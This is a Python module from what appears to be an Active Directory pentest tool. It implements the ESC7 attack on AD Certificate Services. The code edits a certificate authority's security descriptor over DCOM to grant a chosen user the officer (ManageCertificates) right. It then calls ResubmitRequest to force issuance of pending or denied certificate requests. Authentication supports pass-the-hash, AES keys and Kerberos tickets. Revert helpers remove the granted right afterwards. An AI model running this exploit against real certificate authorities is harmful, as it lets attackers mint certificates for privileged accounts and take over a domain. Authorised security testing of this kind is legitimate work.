"""Native ICertAdminD/ICertAdminD2 DCOM operations for ESC7 (ManageCertificates/ManageCA).

All CA-administration reads/writes go through the native async aiosmb DCOM stack
(``SMBMachine.get_ca_security_dcom`` / ``set_ca_security_dcom`` /
``resubmit_cert_request_dcom``) and the security descriptor is parsed/edited with
``winacl`` — zero impacket dependency. The public ``add_officer`` / ``remove_officer`` /
``issue_pending_request`` functions stay synchronous (their call sites are a mix
of ``asyncio.to_thread`` and direct sync calls); they bridge to the async native
calls via ``run_async_sync``.
"""
from __future__ import annotations

from typing import Any, Optional

from adscan_internal import telemetry
from adscan_internal.rich_output import (
    mark_sensitive,
    print_info,
    print_success,
)
from adscan_internal.services.async_bridge import run_async_sync
from adscan_core.rich_output import print_exception

# CA rights constants (matching [MS-WCCE] and certipy's constants)
CA_RIGHT_MANAGE_CA = 1
CA_RIGHT_MANAGE_CERTIFICATES = 2


def _build_ca_smb_config(
    *,
    ca_host: str,
    domain: str,
    username: str,
    password: Optional[str],
    nt_hash: Optional[str],
    ccache_path: Optional[str],
    dc_ip: Optional[str],
    posture_snapshot,
    host_domain: str,
    host_kdc: Optional[str],
    aes_key: Optional[str] = None,
):
    """Build a posture-aware SMBConfig for the CA host (mirrors the collector).

    Two realms, never collapsed (``ca_host_access.ca_host_smb_realms``):
    ``domain`` is the credential's own domain, whose KDC (``dc_ip``) mints the
    TGT; ``host_domain`` is the domain that owns the CA host, whose KDC
    (``host_kdc``) issues the service ticket after the cross-realm referral.
    Both are required so no caller can build a CA connection in one realm by
    omission; use ``ca_connection.ca_admin_smb_config``, which resolves them.
    Collapsing both onto the credential's domain asked that
    domain's KDC for the CA host's ticket: it returned the referral TGT, and the
    CA host rejected it (``KRB_ERR_GENERIC`` / ``0xC000006A``).

    Kerberos is used up front when a ``ccache_path`` or ``aes_key`` is supplied (posture-aware via
    ``posture_snapshot``); otherwise NTLM / pass-the-hash with the recovered
    secret, upgraded to Kerberos by the transport's posture plan. ``SMBConfig.
    __post_init__`` normalises ``target_hostname`` to an FQDN (SPN helper) when
    Kerberos is requested; an IP is preserved as-is.
    """
    from adscan_internal.services.adcs.ca_host_access import ca_host_smb_realms
    from adscan_internal.services.smb_transport import SMBConfig

    realms = ca_host_smb_realms(
        host_domain=str(host_domain or domain),
        credential_domain=str(domain),
        auth_kdc=dc_ip,
        target_kdc=host_kdc or dc_ip,
    )
    return SMBConfig(
        target_ip=ca_host,
        target_hostname=ca_host,
        username=str(username),
        password=password or None,
        nt_hash=nt_hash,
        aes_key=aes_key or None,
        ccache_path=ccache_path,
        use_kerberos=bool(ccache_path or aes_key),
        posture_snapshot=posture_snapshot,
        **realms,
    )


def _resolve_user_sid(
    dc_ip: str, domain: str, username: str, password: str, target_username: str
) -> Optional[bytes]:
    """Return the binary objectSid bytes for target_username (LDAP via badldap)."""
    from adscan_internal.services.ldap_transport_service import ADscanLDAPConfig, ADscanLDAPConnection
    cfg = ADscanLDAPConfig(domain=domain, dc_ip=dc_ip, use_ldaps=False,
                           use_kerberos=False, username=username, password=password)
    with ADscanLDAPConnection(cfg) as conn:
        conn.search(
            search_base=conn.domain_dn,
            search_filter=f"(sAMAccountName={target_username})",
            attributes=["objectSid"],
        )
        if not conn.entries:
            return None
        raw = conn.entries[0].entry_raw_attributes.get("objectSid") or []
        return raw[0] if raw and isinstance(raw[0], bytes) else None


def _apply_ca_right_to_sd(sd_bytes: bytes, user_sid, right: int, add: bool) -> tuple[Optional[bytes], bool]:
    """Pure winacl edit: add/remove ``right`` for ``user_sid`` in the CA SD.

    Returns ``(new_sd_bytes, changed)``. ``new_sd_bytes`` is ``None`` (and
    ``changed`` is ``False``) when the SD is already in the desired state and no
    write is needed. No network — deterministic, unit-testable.
    """
    from winacl.dtyp.ace import ACCESS_ALLOWED_ACE, ACEType, AceFlags
    from winacl.dtyp.security_descriptor import SECURITY_DESCRIPTOR

    sd = SECURITY_DESCRIPTOR.from_bytes(sd_bytes)
    if sd.Dacl is None:
        # A CA's authoritative SD always carries a DACL; a missing one is a
        # parse/protocol anomaly, not a state we can meaningfully edit.
        raise ValueError("CA security descriptor has no DACL")
    aces = sd.Dacl.aces

    for i, ace in enumerate(aces):
        if not isinstance(ace, ACCESS_ALLOWED_ACE):
            continue
        if ace.Sid != user_sid:
            continue
        # Existing allow-ACE for this principal.
        if add:
            if ace.Mask & right:
                return None, False  # already has the right
            ace.Mask |= right
        else:
            if not (ace.Mask & right):
                return None, False  # right already absent
            ace.Mask ^= right
            if ace.Mask == 0:
                aces.pop(i)  # ACE now empty — drop it entirely
        return sd.to_bytes(), True

    # No matching ACE.
    if not add:
        return None, False  # remove on a right that isn't there — already absent
    new_ace = ACCESS_ALLOWED_ACE()
    new_ace.Sid = user_sid
    new_ace.Mask = right
    new_ace.AceFlags = AceFlags(0)
    new_ace.AceType = ACEType.ACCESS_ALLOWED_ACE_TYPE
    aces.append(new_ace)
    return sd.to_bytes(), True


def _modify_ca_right(
    *,
    ca_host: str,
    ca_name: str,
    dc_ip: str,
    domain: str,
    username: str,
    password: str,
    target_username: str,
    right: int,
    add: bool,
    host_domain: str,
    host_kdc: Optional[str],
    auth_kdc: Optional[str] = None,
    nt_hash: Optional[str] = None,
    ccache_path: Optional[str] = None,
    posture_snapshot=None,
    outcome: Optional[dict] = None,
) -> tuple[bool, Optional[str]]:
    """Add or remove a CA right (ManageCA=1 or ManageCertificates=2) for target_username.

    ``domain`` is the account's domain, ``dc_ip`` the domain controller the
    trustee's SID is read from; the CA connection signs in with the account's
    TGT from ``auth_kdc`` (default ``dc_ip``) and asks ``host_domain`` (the
    domain that owns the CA host, ``ca_connection.ca_host_realm``) at
    ``host_kdc`` for the CA host's ticket.

    Native aiosmb DCOM (GetCASecurity → winacl SD edit → SetCASecurity).
    Synchronous — call via ``asyncio.to_thread`` from async contexts or directly.

    ``outcome``, when given, receives ``changed``: True when the security
    descriptor was rewritten, False when the right was already in the requested
    state. A grant that was already there is not ADscan's change: the caller
    must neither record it nor remove it afterwards.
    """
    try:
        from winacl.dtyp.sid import SID

        sid_bytes = _resolve_user_sid(dc_ip, domain, username, password, target_username)
        if not sid_bytes:
            return False, f"User {target_username!r} not found in LDAP"
        user_sid = SID.from_bytes(sid_bytes)
        if outcome is not None:
            # The revert reuses it: a cleanup or privileged account removing the
            # right does not need to resolve the trustee again.
            outcome["target_sid_hex"] = sid_bytes.hex()

        smb_config = _build_ca_smb_config(
            ca_host=ca_host, domain=domain, username=username, password=password,
            nt_hash=nt_hash, ccache_path=ccache_path, dc_ip=auth_kdc or dc_ip,
            posture_snapshot=posture_snapshot,
            host_domain=host_domain, host_kdc=host_kdc,
        )

        async def _run() -> tuple[bool, int]:
            from adscan_internal.services.smb_transport import smb_machine_with_fallback

            async with smb_machine_with_fallback(smb_config) as machine:
                sd_bytes, err = await machine.get_ca_security_dcom(ca_name)
                if err is not None:
                    raise err
                if sd_bytes is None:
                    raise RuntimeError("GetCASecurity returned no security descriptor")

                new_sd_bytes, changed = _apply_ca_right_to_sd(sd_bytes, user_sid, right, add)
                if not changed:
                    return False, 0

                error_code, set_err = await machine.set_ca_security_dcom(ca_name, new_sd_bytes)
                if set_err is not None:
                    raise set_err
                return True, int(error_code)

        did_write, error_code = run_async_sync(_run())
        if outcome is not None:
            outcome["changed"] = bool(did_write)

        if not did_write:
            if add:
                print_info(
                    f"ESC7: {mark_sensitive(target_username, 'user')} already has "
                    f"right={right} on {ca_name!r}"
                )
            return True, None

        if error_code == 0:
            action = "added" if add else "removed"
            print_success(
                f"ESC7: right={right} {action} for "
                f"{mark_sensitive(target_username, 'user')} on {ca_name!r}"
            )
            return True, None
        return False, f"SetCASecurity returned ErrorCode={error_code}"

    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False, str(exc)


def ca_right_present(sd_bytes: bytes, user_sid: Any, right: int) -> bool:
    """True when an allow-ACE in the CA security descriptor grants ``right`` to ``user_sid``."""
    from winacl.dtyp.ace import ACCESS_ALLOWED_ACE
    from winacl.dtyp.security_descriptor import SECURITY_DESCRIPTOR

    sd = SECURITY_DESCRIPTOR.from_bytes(sd_bytes)
    if sd.Dacl is None:
        return False
    return any(
        isinstance(ace, ACCESS_ALLOWED_ACE) and ace.Sid == user_sid and bool(ace.Mask & right)
        for ace in sd.Dacl.aces
    )


def revoke_ca_right_confirmed(
    *, smb_config: Any, ca_name: str, target_sid_hex: str, right: int
) -> tuple[bool, Optional[str]]:
    """Remove ``right`` from a trustee on the CA and confirm it by re-reading the SD.

    ``smb_config`` authenticates as whoever performs the revert (the shared
    revert precedence builds it per candidate). GetCASecurity, edit, then
    SetCASecurity, then GetCASecurity again: ``(True, None)`` only when the
    re-read no longer grants the right. Synchronous; never raises.
    """
    try:
        from winacl.dtyp.sid import SID

        user_sid = SID.from_bytes(bytes.fromhex(target_sid_hex))

        async def _run() -> tuple[bool, Optional[str]]:
            from adscan_internal.services.smb_transport import smb_machine_with_fallback

            async with smb_machine_with_fallback(smb_config) as machine:
                sd_bytes, err = await machine.get_ca_security_dcom(ca_name)
                if err is not None:
                    return False, f"GetCASecurity failed: {err}"
                new_sd, changed = _apply_ca_right_to_sd(sd_bytes, user_sid, right, False)
                if changed:
                    code, set_err = await machine.set_ca_security_dcom(ca_name, new_sd)
                    if set_err is not None:
                        return False, f"SetCASecurity failed: {set_err}"
                    if int(code or 0) != 0:
                        return False, f"SetCASecurity returned ErrorCode={code}"
                reread, err = await machine.get_ca_security_dcom(ca_name)
                if err is not None or reread is None:
                    return False, f"GetCASecurity re-read failed: {err}"
                if ca_right_present(reread, user_sid, right):
                    return False, "the CA security descriptor still grants the right"
                return True, None

        return run_async_sync(_run())
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False, str(exc)


def add_officer(
    *, ca_host: str, ca_name: str, dc_ip: str, domain: str,
    username: str, password: str, target_username: str,
    host_domain: str, host_kdc: Optional[str], auth_kdc: Optional[str] = None,
    nt_hash: Optional[str] = None, ccache_path: Optional[str] = None,
    posture_snapshot=None, outcome: Optional[dict] = None,
) -> tuple[bool, Optional[str]]:
    """Grant ManageCertificates (officer role) to target_username on ca_name."""
    return _modify_ca_right(
        ca_host=ca_host, ca_name=ca_name, dc_ip=dc_ip, domain=domain,
        username=username, password=password, target_username=target_username,
        right=CA_RIGHT_MANAGE_CERTIFICATES, add=True,
        host_domain=host_domain, host_kdc=host_kdc, auth_kdc=auth_kdc,
        nt_hash=nt_hash, ccache_path=ccache_path, posture_snapshot=posture_snapshot,
        outcome=outcome,
    )


def remove_officer(
    *, ca_host: str, ca_name: str, dc_ip: str, domain: str,
    username: str, password: str, target_username: str,
    host_domain: str, host_kdc: Optional[str], auth_kdc: Optional[str] = None,
    nt_hash: Optional[str] = None, ccache_path: Optional[str] = None,
    posture_snapshot=None,
) -> tuple[bool, Optional[str]]:
    """Revoke ManageCertificates (officer role) from target_username on ca_name."""
    return _modify_ca_right(
        ca_host=ca_host, ca_name=ca_name, dc_ip=dc_ip, domain=domain,
        username=username, password=password, target_username=target_username,
        right=CA_RIGHT_MANAGE_CERTIFICATES, add=False,
        host_domain=host_domain, host_kdc=host_kdc, auth_kdc=auth_kdc,
        nt_hash=nt_hash, ccache_path=ccache_path, posture_snapshot=posture_snapshot,
    )


def issue_pending_request(
    *,
    ca_host: str,
    ca_name: str,
    request_id: int,
    username: str,
    password: str,
    domain: str,
    host_domain: str,
    host_kdc: Optional[str],
    nt_hash: Optional[str] = None,
    dc_ip: Optional[str] = None,
    ccache_path: Optional[str] = None,
    posture_snapshot=None,
) -> tuple[bool, Optional[str]]:
    """Issue a pending/denied certificate request via ICertAdminD.ResubmitRequest.

    Requires ManageCertificates right. Native aiosmb DCOM. Synchronous — call via
    ``asyncio.to_thread`` from async contexts or directly. ``domain``/``dc_ip``
    are the account's realm and KDC; ``host_domain``/``host_kdc`` the realm that
    owns the CA host (``ca_connection.ca_host_realm``).
    """
    try:
        smb_config = _build_ca_smb_config(
            ca_host=ca_host, domain=domain, username=username, password=password,
            nt_hash=nt_hash, ccache_path=ccache_path, dc_ip=dc_ip,
            posture_snapshot=posture_snapshot,
            host_domain=host_domain, host_kdc=host_kdc,
        )

        print_info(
            f"ESC7: issuing request ID {request_id} via ICertAdminD on "
            f"{mark_sensitive(ca_host, 'hostname')}..."
        )

        async def _run() -> int:
            from adscan_internal.services.smb_transport import smb_machine_with_fallback

            async with smb_machine_with_fallback(smb_config) as machine:
                disposition, err = await machine.resubmit_cert_request_dcom(ca_name, int(request_id))
                if err is not None:
                    raise err
                return int(disposition)

        disposition = run_async_sync(_run())

        # disposition 3 = CR_DISP_ISSUED (success)
        # disposition 0 = CR_DISP_INCOMPLETE (CA accepted, cert may be retrievable)
        if disposition in (3, 0):
            print_success(f"ESC7: request ID {request_id} issued (disposition={disposition}).")
            return True, None
        return False, f"ResubmitRequest returned disposition={disposition}"

    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False, str(exc)
